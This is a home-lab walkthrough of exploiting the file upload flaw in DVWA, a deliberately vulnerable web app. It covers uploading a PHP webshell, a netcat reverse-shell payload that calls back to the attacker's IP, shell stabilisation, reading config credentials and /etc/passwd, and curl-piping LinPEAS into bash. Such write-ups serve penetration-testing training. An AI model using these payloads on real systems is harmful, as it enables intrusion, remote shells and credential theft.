# DVWA – File Upload Exploitation & Post-Exploitation
**Lab Environment:** Home Lab (Proxmox)  
**Attacker:** Kali Linux – `192.168.10.148`  
**Victim:** Ubuntu Server (DVWA) – `192.168.10.145`  
**Security Level:** Low  

---

## 1. Objective
Exploit the DVWA File Upload vulnerability to gain a reverse shell on the victim machine, stabilise the shell, and perform post-exploitation recon.

---

## 2. Tools Used
| Tool | Purpose |
|---|---|
| Netcat (`nc`) | Reverse shell listener on Kali |
| curl | Send URL-encoded payload to webshell |
| python3 pty | Shell stabilisation |
| LinPEAS | Automated privilege escalation enumeration |

---

## 3. Step-by-Step Walkthrough

### Step 1 – Create the Webshell
Created a simple PHP webshell file `shell.php`:
```php
<?php system($_GET["cmd"]); ?>
```
- `system()` executes OS commands
- `$_GET["cmd"]` passes the command via URL parameter
- File must be `.php` so the server executes it

### Step 2 – Upload the Webshell
Uploaded `shell.php` via the DVWA File Upload page (Low security — no file type restrictions).

File landed at:
```
/var/www/html/dvwa/hackable/uploads/shell.php
```

### Step 3 – Verify Code Execution
Tested the webshell in the browser:
```
http://192.168.10.145/dvwa/hackable/uploads/shell.php?cmd=whoami
```
Returned: `www-data` — confirmed remote code execution.

---

### Step 4 – Set Up Netcat Listener on Kali
```bash
nc -lvnp 4444
```
| Flag | Meaning |
|---|---|
| `-l` | Listen for incoming connection |
| `-v` | Verbose — shows connection events |
| `-n` | No DNS lookup, use raw IPs |
| `-p` | Specify port number |

---

### Step 5 – Create the Reverse Shell Payload
Because the command contained special characters (`;`, `&`, `|`) that browsers and terminals mangle, we saved the command to a script file on Kali instead of pasting directly.

**Opened nano on Kali:**
```bash
nano payload.sh
```

**Pasted the payload inside nano:**
```bash
curl "http://192.168.10.145/dvwa/hackable/uploads/shell.php" \
  --get \
  --data-urlencode "cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.10.148 4444 >/tmp/f"
```

**Why curl with `--data-urlencode`:**  
Automatically encodes special characters (`;`, `&`, `|`, spaces) so they reach the server intact. Avoids manual URL encoding.

**What the reverse shell command does:**
```
rm /tmp/f              → remove old named pipe if it exists
mkfifo /tmp/f          → create a named pipe (communication tunnel)
cat /tmp/f             → read from the pipe
| /bin/bash -i         → feed into interactive bash
2>&1                   → redirect stderr to stdout
| nc 192.168.10.148 4444  → send output to Kali listener
>/tmp/f                → loop output back into the pipe
```

**Ran the script:**
```bash
bash payload.sh
```

Netcat listener caught the connection → shell received as `www-data`.

---

### Step 6 – Shell Stabilisation
A raw netcat shell is unstable — Ctrl+C kills it, no tab completion, messy output.

**Upgrade to proper TTY on victim:**
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**Background the shell on Kali:**
```
Ctrl+Z
```

**Fix terminal settings on Kali:**
```bash
stty raw -echo; fg
```
| Part | Meaning |
|---|---|
| `stty raw` | Pass keystrokes directly without buffering |
| `-echo` | Stop terminal echoing characters twice |
| `fg` | Bring backgrounded shell back to foreground |

**Set terminal type on victim:**
```bash
export TERM=xterm
```

Result: Fully interactive shell with tab completion, Ctrl+C works normally.

---

## 4. Post-Exploitation Recon

### System Info
```bash
whoami       # www-data
id           # uid=33(www-data) gid=33(www-data)
uname -a     # Linux lab 6.8.0-110-generic (Ubuntu 24.04)
cat /etc/passwd   # One real user: lab (uid=1000)
```

### Privilege Escalation Attempts
| Check | Command | Result |
|---|---|---|
| Sudo rights | `sudo -l` | Password required — no access |
| SUID binaries | `find / -perm -4000 -type f 2>/dev/null` | All standard system binaries — nothing exploitable |
| Config credentials | `cat /var/www/html/dvwa/config/config.inc.php` | Found `p@ssw0rd` for DB user `dvwa` |
| Password reuse | `su lab` with `p@ssw0rd` | Failed — not reused |
| Crontabs | `cat /etc/crontab` | Only standard system jobs |
| Kernel exploits | LinPEAS scan | No matching CVEs for kernel 6.8.0-110 |
| Snapd | `snap version` → 2.74.1 | Too new — dirty_sock patched |

### LinPEAS
Served LinPEAS from Kali HTTP server to victim:

**Kali (HTTP server):**
```bash
cd /tmp
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8080
```

**Victim (download and run):**
```bash
curl http://192.168.10.148:8080/linpeas.sh | bash
```

**Notable findings:**
- Snapd socket `/run/snapd.socket` world-writable (666) — but snapd too new to exploit
- User namespaces enabled (`unpriv_userns_clone=1`)
- No kernel CVEs matched
- No writable paths outside DVWA and `/tmp`

---

## 5. Outcome
| Phase | Result |
|---|---|
| Initial Access | ✅ Webshell uploaded and executed |
| Remote Code Execution | ✅ Command execution as `www-data` |
| Reverse Shell | ✅ Stable interactive shell on Kali |
| Privilege Escalation | ❌ No path found — well-hardened box |

**Lesson:** Not every box has an easy privesc path. Full recon + LinPEAS is the correct methodology. Document findings even when escalation isn't possible.

---

## 6. Key Takeaways
- Always URL-encode reverse shell payloads — use `curl --data-urlencode` or a script file to avoid terminal mangling
- Stabilise shells immediately after catching them — raw netcat shells are fragile
- Credential reuse is common — always try found passwords against local users
- LinPEAS automates what would take hours of manual checking
- A patched, up-to-date kernel severely limits kernel exploit options

---

*Lab: DVWA File Upload – Low Security | Date: April 2026*
